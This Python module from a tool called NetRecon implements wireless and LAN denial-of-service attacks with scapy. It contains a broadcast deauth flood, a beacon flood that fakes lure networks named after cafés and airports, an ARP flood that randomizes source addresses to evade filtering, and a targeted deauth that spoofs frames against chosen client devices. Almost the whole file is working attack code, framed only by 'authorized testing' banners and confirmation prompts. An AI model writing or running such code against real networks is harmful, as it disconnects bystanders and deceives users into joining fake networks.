"""
NetRecon — Stress Testing Engine
Network load testing: deauth flood, beacon flood, ARP flood.
FOR AUTHORIZED TESTING ONLY.
"""

import time
import random
import string
from netrecon.utils.console import (
    console, print_success, print_error, print_info, print_warning, confirm_action
)


def deauth_flood(interface: str, channel: int, duration: int = 30) -> int:
    """Broadcast deauth flood on a channel — disconnects all clients from all APs.

    Args:
        interface: Monitor mode interface
        channel: WiFi channel to flood
        duration: Duration in seconds

    Returns:
        Number of frames sent
    """
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp
    import subprocess

    console.print("\n[danger]  ╔══════════════════════════════════════════╗[/danger]")
    console.print("[danger]  ║  DEAUTH FLOOD — NETWORK STRESS TEST     ║[/danger]")
    console.print("[danger]  ║  This will disrupt ALL devices on CH {:<3} ║[/danger]".format(channel))
    console.print("[danger]  ╚══════════════════════════════════════════╝[/danger]")

    if not confirm_action(
        f"Flood channel {channel} with deauth frames for {duration}s? "
        "This will disconnect ALL devices on this channel."
    ):
        print_warning("Cancelled.")
        return 0

    # Set channel
    subprocess.run(
        ["iw", "dev", interface, "set", "channel", str(channel)],
        capture_output=True, text=True, timeout=5
    )

    # Broadcast deauth frame
    dot11 = Dot11(
        addr1="ff:ff:ff:ff:ff:ff",
        addr2="ff:ff:ff:ff:ff:ff",
        addr3="ff:ff:ff:ff:ff:ff",
    )
    frame = RadioTap() / dot11 / Dot11Deauth(reason=7)

    sent = 0
    start = time.time()

    print_info(f"Flooding channel {channel} for {duration}s...")
    try:
        while time.time() - start < duration:
            sendp(frame, iface=interface, count=10, inter=0.01, verbose=False)
            sent += 10
            elapsed = int(time.time() - start)
            console.print(
                f"[muted]  Sent: {sent} frames | Elapsed: {elapsed}s / {duration}s[/muted]",
                end="\r"
            )
    except KeyboardInterrupt:
        print_warning("\nStopped by user.")

    console.print()
    print_success(f"Deauth flood complete. Sent {sent} frames in {int(time.time() - start)}s")
    return sent


def beacon_flood(
    interface: str,
    ssid_list: list[str] | None = None,
    channel: int = 6,
    count: int = 50,
    duration: int = 30,
) -> int:
    """Beacon flood — create fake WiFi networks.

    Args:
        interface: Monitor mode interface
        ssid_list: List of fake SSIDs (auto-generated if None)
        channel: Channel to broadcast on
        count: Number of fake networks
        duration: Duration in seconds

    Returns:
        Number of beacon frames sent
    """
    from scapy.all import RadioTap, Dot11, Dot11Beacon, Dot11Elt, sendp, RandMAC
    import subprocess

    if ssid_list is None:
        ssid_list = [_random_ssid() for _ in range(count)]
    else:
        # Pad to count
        while len(ssid_list) < count:
            ssid_list.append(_random_ssid())

    console.print("\n[danger]  ╔══════════════════════════════════════════╗[/danger]")
    console.print("[danger]  ║  BEACON FLOOD — FAKE NETWORK GENERATOR  ║[/danger]")
    console.print(f"[danger]  ║  Creating {count:>3} fake SSIDs on CH {channel:<3}      ║[/danger]")
    console.print("[danger]  ╚══════════════════════════════════════════╝[/danger]")

    if not confirm_action(f"Create {count} fake WiFi networks on channel {channel} for {duration}s?"):
        print_warning("Cancelled.")
        return 0

    # Set channel
    subprocess.run(
        ["iw", "dev", interface, "set", "channel", str(channel)],
        capture_output=True, text=True, timeout=5
    )

    # Build beacon frames
    frames = []
    for ssid in ssid_list[:count]:
        fake_mac = str(RandMAC())
        dot11 = Dot11(
            type=0, subtype=8,
            addr1="ff:ff:ff:ff:ff:ff",
            addr2=fake_mac,
            addr3=fake_mac,
        )
        beacon = Dot11Beacon(cap="ESS+privacy")
        essid = Dot11Elt(ID="SSID", info=ssid.encode(), len=len(ssid))
        channel_elt = Dot11Elt(ID="DSset", info=bytes([channel]))
        rates = Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x0c\x12\x18\x24")

        frame = RadioTap() / dot11 / beacon / essid / channel_elt / rates
        frames.append(frame)

    sent = 0
    start = time.time()

    print_info(f"Broadcasting {count} fake SSIDs...")
    try:
        while time.time() - start < duration:
            for frame in frames:
                sendp(frame, iface=interface, verbose=False)
                sent += 1
            elapsed = int(time.time() - start)
            console.print(
                f"[muted]  Sent: {sent} beacons | Elapsed: {elapsed}s / {duration}s[/muted]",
                end="\r"
            )
    except KeyboardInterrupt:
        print_warning("\nStopped by user.")

    console.print()
    print_success(f"Beacon flood complete. Sent {sent} beacon frames.")
    return sent


def arp_flood(interface: str, target_ip: str, duration: int = 30) -> int:
    """ARP request flood — overwhelm a target with ARP requests.

    Args:
        interface: Network interface
        target_ip: Target IP address
        duration: Duration in seconds

    Returns:
        Number of ARP packets sent
    """
    from scapy.all import ARP, Ether, sendp, RandMAC

    console.print("\n[danger]  ╔══════════════════════════════════════════╗[/danger]")
    console.print("[danger]  ║  ARP FLOOD — NETWORK STRESS TEST        ║[/danger]")
    console.print(f"[danger]  ║  Target: {target_ip:<32} ║[/danger]")
    console.print("[danger]  ╚══════════════════════════════════════════╝[/danger]")

    if not confirm_action(f"ARP flood {target_ip} for {duration}s?"):
        print_warning("Cancelled.")
        return 0

    # Craft ARP request
    ether = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp = ARP(pdst=target_ip, op=1)  # ARP request

    sent = 0
    start = time.time()

    print_info(f"Flooding {target_ip} with ARP requests...")
    try:
        while time.time() - start < duration:
            # Randomize source MAC to avoid filtering
            ether.src = str(RandMAC())
            arp.hwsrc = ether.src
            arp.psrc = f"192.168.{random.randint(0,255)}.{random.randint(1,254)}"

            sendp(ether / arp, iface=interface, count=10, inter=0.001, verbose=False)
            sent += 10
            elapsed = int(time.time() - start)
            console.print(
                f"[muted]  Sent: {sent} packets | Elapsed: {elapsed}s / {duration}s[/muted]",
                end="\r"
            )
    except KeyboardInterrupt:
        print_warning("\nStopped by user.")

    console.print()
    print_success(f"ARP flood complete. Sent {sent} packets.")
    return sent


def targeted_deauth_stress(
    interface: str,
    ap_bssid: str,
    ap_channel: int,
    client_macs: list[str],
    packet_count: int = 100,
    interval: float = 0.05,
) -> dict:
    """Send N deauth frames to each selected client on a target AP.

    This is the "Network Stress Test" — it bombards specific devices that
    are already connected to a WiFi router with deauthentication frames.
    Think of it like repeatedly knocking on someone's door and asking them
    to leave — the device gets confused, disconnects, and keeps trying to
    reconnect (stress test).

    Args:
        interface:    Monitor mode WiFi card (e.g. wlan0)
        ap_bssid:     The router's MAC address (e.g. AA:BB:CC:DD:EE:FF)
        ap_channel:   The WiFi channel the router is on (1-165)
        client_macs:  List of client device MACs to target
        packet_count: How many deauth frames to send per client
        interval:     Pause between each frame in seconds

    Returns:
        Dict with stats: {client_mac: frames_sent}
    """
    import subprocess
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp

    console.print("\n[danger]  ╔════════════════════════════════════════════════╗[/danger]")
    console.print("[danger]  ║  ⚡ NETWORK STRESS TEST — TARGETED DEAUTH     ║[/danger]")
    console.print("[danger]  ║  FOR AUTHORIZED / OWN NETWORK TESTING ONLY   ║[/danger]")
    console.print("[danger]  ╚════════════════════════════════════════════════╝[/danger]")

    console.print(f"\n[info]  Router (AP):  [key]{ap_bssid}[/key]  CH:{ap_channel}[/info]")
    console.print(f"[info]  Targets:      [key]{len(client_macs)} device(s)[/key][/info]")
    console.print(f"[info]  Frames each:  [key]{packet_count}[/key][/info]")
    console.print(f"[info]  Interval:     [key]{interval}s[/key]\n[/info]")

    if not confirm_action(
        f"Send {packet_count} deauth frames to {len(client_macs)} device(s)? "
        "Devices will be temporarily disconnected."
    ):
        print_warning("Stress test cancelled.")
        return {}

    # Lock the interface to the correct channel
    print_info(f"Locking {interface} to channel {ap_channel}...")
    subprocess.run(
        ["iw", "dev", interface, "set", "channel", str(ap_channel)],
        capture_output=True, text=True, timeout=5,
    )

    results: dict[str, int] = {}

    try:
        from netrecon.utils.tui import tui as _tui
        _tui_on = _tui.is_active
    except Exception:
        _tui_on = False
        _tui = None

    for idx, mac in enumerate(client_macs):
        if _tui_on and _tui:
            _tui.log(f"▸ Targeting device: {mac}  ({_mac_vendor_hint(mac)})",
                     style="bold yellow")
            _tui.set_status(f"Deauthing {mac}  [{idx+1}/{len(client_macs)}]", pct=0)
        else:
            console.print(
                f"\n[warning]  ▸ Targeting device: [key]{mac}[/key]"
                f"  ({_mac_vendor_hint(mac)})[/warning]"
            )

        # Deauth frame: AP → Client
        pkt_ap_to_client = (
            RadioTap()
            / Dot11(addr1=mac, addr2=ap_bssid, addr3=ap_bssid)
            / Dot11Deauth(reason=7)
        )
        # Deauth frame: Client → AP (spoof)
        pkt_client_to_ap = (
            RadioTap()
            / Dot11(addr1=ap_bssid, addr2=mac, addr3=ap_bssid)
            / Dot11Deauth(reason=7)
        )

        sent = 0
        try:
            if _tui_on and _tui:
                # TUI path: update status bar per burst, log to panel
                for j in range(packet_count):
                    sendp(pkt_ap_to_client, iface=interface, verbose=False)
                    sendp(pkt_client_to_ap, iface=interface, verbose=False)
                    sent += 2
                    if j % 10 == 0:
                        pct = ((j + 1) / packet_count) * 100
                        _tui.set_status(
                            f"Deauthing {mac}  {j+1}/{packet_count} frames"
                            f"  [{idx+1}/{len(client_macs)}]",
                            pct=pct,
                        )
                    time.sleep(interval)
            else:
                # Non-TUI path: use Rich Progress bar
                from rich.progress import (
                    Progress, SpinnerColumn, BarColumn,
                    TextColumn, TimeElapsedColumn,
                )
                with Progress(
                    SpinnerColumn(),
                    TextColumn("[bold red]{task.description}"),
                    BarColumn(bar_width=30),
                    TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                    TextColumn("• {task.completed}/{task.total} frames"),
                    TimeElapsedColumn(),
                    console=console,
                ) as prog:
                    task = prog.add_task(f"Deauthing {mac}", total=packet_count)
                    for _ in range(packet_count):
                        sendp(pkt_ap_to_client, iface=interface, verbose=False)
                        sendp(pkt_client_to_ap, iface=interface, verbose=False)
                        sent += 2
                        prog.advance(task)
                        time.sleep(interval)

        except KeyboardInterrupt:
            if _tui_on and _tui:
                _tui.log_warn(f"Stopped early — {sent} frames sent to {mac}")
            else:
                print_warning(f"\nStopped early — sent {sent} frames to {mac}")

        results[mac] = sent
        if _tui_on and _tui:
            _tui.log_ok(f"Done {mac} — {sent} frames sent")
        else:
            print_success(f"  Done: {sent} frames sent to {mac}")


    # Summary
    total = sum(results.values())
    if _tui_on and _tui:
        _tui.log_ok(f"Stress test complete — {total} total frames sent")
        _tui.set_status(f"Complete — {total} frames sent to {len(client_macs)} device(s)", pct=100)
    else:
        console.print(f"\n[success]  ✓ Stress test complete — {total} total frames sent[/success]")
    return results



def _mac_vendor_hint(mac: str) -> str:
    """Give a rough guess at device type from MAC OUI prefix.

    This uses a tiny hardcoded map of common manufacturers — just to make
    the output friendlier. It is NOT exhaustive.
    """
    oui = mac.upper().replace(":", "")[:6]
    # Tiny OUI → vendor map (top IoT/mobile vendors)
    vendors = {
        "FCFB": "Apple",    "A4C3": "Apple",    "3C9C": "Apple",
        "7C11": "Samsung",  "8C77": "Samsung",  "F0E7": "Samsung",
        "00E0": "Microsoft","DC53": "Xiaomi",   "0023": "Qualcomm",
        "4047": "Motorola", "00F4": "Intel",    "3C52": "Intel",
        "D8F2": "Realtek",  "B8D7": "Huawei",   "4CE1": "Huawei",
        "606B": "OnePlus",  "9844": "OnePlus",  "18CC": "Amazon",
        "74C6": "Amazon",   "F04F": "Google",   "6480": "Google",
    }
    hint = vendors.get(oui[:4], vendors.get(oui[:6], "Unknown device"))
    return hint


def _random_ssid() -> str:
    """Generate a random but realistic-looking SSID."""
    prefixes = [
        "Free_WiFi", "Airport_WiFi", "Hotel_Guest", "Starbucks_",
        "McDonalds_Free", "Public_Net", "Guest_WiFi", "OpenNet_",
        "CoffeeShop_", "Library_WiFi", "Campus_Net", "5G_Test_",
        "Hacked_", "FBI_Surveillance_Van_", "Not_A_Virus_",
        "TotallyLegit_", "DefinitelyNotFake_", "Free_Bitcoin_",
    ]
    prefix = random.choice(prefixes)
    suffix = "".join(random.choices(string.digits, k=random.randint(2, 4)))
    return f"{prefix}{suffix}"
